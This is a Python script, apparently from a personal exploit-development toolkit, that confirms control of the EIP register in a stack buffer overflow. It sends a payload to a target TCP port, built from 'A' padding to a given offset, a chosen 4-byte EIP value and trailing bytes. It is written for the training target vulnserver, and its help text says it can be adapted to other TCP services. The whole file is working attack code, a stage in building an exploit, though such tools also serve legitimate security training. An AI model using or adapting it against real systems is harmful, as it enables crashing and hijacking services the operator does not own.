import socket
import argparse
import sys

def print_help():
    print("""
EIP Overwrite Checker for Buffer Overflow Vulnerability Detection
---------------------------------------------------------------------

SYNOPSIS
    python3 overwrite.py [-i IP] [-p PORT] [-off OFFSET] [-eval] [-h] [--help]
    python3 overwrite.py [--ip IP] [--port PORT] [--offset OFFSET] [-h] [--help]

DESCRIPTION
    Designed to check Overwrite Capability to EIP in buffer overflow vulnerabilities by sending a fixed pattern at offset.
    Use after identifying exact offset with findoff.py - Ideal for testing vulnserver by Sorathiya Viral.    
    
    Tested with vulnserver only, but can be adapted for other TCP services by modifying the payload and response handling logic.

OPTIONS
    -i IP       --ip IP             Target IP address (REQUIRED)
    -p PORT     --port PORT         Target TCP port (REQUIRED) [1-65535]
    -off OFFSET --offset OFFSET     Exact offset to EIP (REQUIRED)
    -eval VAL   --eip-value VAL     EIP value to overwrite (8 hex chars, e.g., 41343341) (optional, default: 42424242)

    -h          --help              Show this help message and exit

VALID ARGUMENTS
    IP          : valid IPv4 format (xxx.xxx.xxx.xxx)
    PORT        : 1-65535
    OFFSET      : 16-10000 (exact offset to EIP identified with findoff.py)
    EIP_VALUE   : 8-character hex value to overwrite EIP (e.g., 41343341)

AUTHOR
    Sorathiya Viral - https://github.com/Sorathiya-Viral

VERSION
    1.0 (2026-02-07) - Added command-line options for IP, PORT, and OFFSET to make the script more flexible and reusable.
    """)
    sys.exit(0)


def validate_args(ip, port, offset, eip_value):
    """
    Standalone argument validator - returns True/False only.
    Note: This is a basic validation and can be enhanced with more robust checks
    """
    # IP validation (basic IPv4 format check)
    ip_parts = ip.strip().split('.')
    if len(ip_parts) != 4:
        return False
    for part in ip_parts:
        if not part.isdigit():
            return False
        num = int(part)
        if num < 0 or num > 255:
            return False
    
    # Port validation
    if not isinstance(port, int) or not (1 <= port <= 65535):
        return False
    
    # Length validations
    if not isinstance(offset, int) or offset < 16 or offset > 10000:
        return False
    
    # EIP value validation (if provided)
    if eip_value is not None:
        if not isinstance(eip_value, str) or len(eip_value) != 8:
            return False
        try:
            int(eip_value, 16)  # Check if it's a valid hex string
        except ValueError:
            return False
    
    return True


def main(TARGET_IP, TARGET_PORT, OFFSET_EIP, EIP_VALUE='42424242'):

    if not validate_args(TARGET_IP, TARGET_PORT, OFFSET_EIP, EIP_VALUE):
        print("\n[!] Invalid arguments provided. Please check the help manual for correct usage.\n")
        sys.exit(1)

    padding  = b"A" * OFFSET_EIP
    eip_test = bytes.fromhex(EIP_VALUE)
    tail     = b"C" * 20

    payload = padding + eip_test + tail

    s = None
    try:
        print(f"[*] Sending {len(payload)} bytes to confirm EIP overwrite...")
        s = socket.socket()
        s.settimeout(0.5)
        s.connect((TARGET_IP, TARGET_PORT))
        s.sendall(payload)
        
        print(f"\n[+] Payload sent : EIP value should be 0x{EIP_VALUE}.")
        print("   [+] If yes, OFFSET_EIP is correct.")
        print("   [!] If not, adjust OFFSET_EIP and try again.")
        
        return True
    except Exception as e:
        print(f"\n[!] Connection error : {e}")
        return False
    finally:
        if s:
            try:
                s.close()
            except:
                pass


if __name__ == "__main__":

    for arg in sys.argv[1:]:
        if arg in ['-h', '--help']:
            print_help()

    # Check for no args or help flag first
    if len(sys.argv) == 1:
        print("\n[!] No arguments provided. Use -h or --help for usage information.\n")

    parser = argparse.ArgumentParser(
        add_help=False,
        description='EIP overwrite checker for vulnserver to confirm that we can overwrite EIP at the identified offset.'
    )

    parser.add_argument('-i', '--ip', type=str, required=True, help='Target IP')
    parser.add_argument('-p', '--port', type=int, required=True, help='Target Port')
    parser.add_argument('-off', '--offset', type=int, required=True, help='Exact offset to EIP')
    parser.add_argument('-eval', '--eip-value', type=str, default='42424242', help='EIP value to overwrite (8 hex chars, default: 42424242)')

    try:
        args = parser.parse_args()
        main(args.ip, args.port, args.offset, args.eip_value)
    except SystemExit:
        print("\n[!] Something is wrong with the arguments provided .... Use following Help Manual for correct usage.\n")
        print_help()
